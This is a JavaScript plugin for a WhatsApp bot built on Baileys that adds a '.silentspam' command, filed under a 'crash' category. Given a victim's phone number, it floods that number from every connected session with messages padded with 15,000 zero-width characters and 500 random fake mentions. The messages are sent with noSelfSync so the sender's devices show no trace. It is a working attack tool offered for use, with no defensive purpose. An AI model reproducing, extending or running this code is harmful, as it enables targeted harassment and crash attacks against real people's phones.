// plugins/silentspam.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.sendMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

cmd({
    pattern: 'silentspam',
    alias: ['invispam', 'ghostspam'],
    desc: 'Invisible spam — noSelfSync true + repeated msgId reuse',
    category: 'crash',
    react: '👻',
    use: '.silentspam 923XXXXXXXXX [count]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const target = (args[0] || '').replace(/[^0-9]/g, '');
    const count = Math.max(1, Math.min(parseInt(args[1], 10) || 20, 100));

    if (!target || target.length < 10 || target.length > 15) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.silentspam 923XXXXXXXXX [count]\`\n` +
            `*Example:* \`.silentspam 923001234567 20\``
        );
    }

    const targetJid = `${target}@s.whatsapp.net`;
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `👻 *SILENTSPAM START*\n\n` +
            `╭┈───〔 👻 *SILENT SPAM* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${target}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Count/session: ${count}\n` +
            `┋⋄ ➠ Mode: noSelfSync + msgId reuse\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    let ok = 0, fail = 0;

    await Promise.allSettled(sessions.map(async ({ sock }) => {
        for (let i = 0; i < count; i++) {
            try {
                // same msgId reuse — receiver pe notification aayenge, sender pe nahi
                const msgId = 'SILENT' + Date.now().toString(36).toUpperCase() + '_' + i;

                await sock.relayMessage(targetJid, {
                    extendedTextMessage: {
                        text: '\u200B'.repeat(15000) + 'silent_' + i,
                        contextInfo: {
                            mentionedJid: Array.from({ length: 500 }, () =>
                                '1' + Math.floor(Math.random() * 900000) + '@s.whatsapp.net'
                            )
                        }
                    }
                }, {
                    messageId: msgId,
                    noSelfSync: true
                });
                ok++;
            } catch (_) { fail++; }
            await delay(400);
        }
    }));

    const summary =
        `╭┈───〔 ✅ *SILENTSPAM DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Target: ${target}\n` +
        `┋⋄ ➠ Sessions: ${sessions.length}\n` +
        `┋⋄ ➠ Count/session: ${count}\n` +
        `┋⋄ ➠ Sent: ${ok} ✓ | ${fail} ✗\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});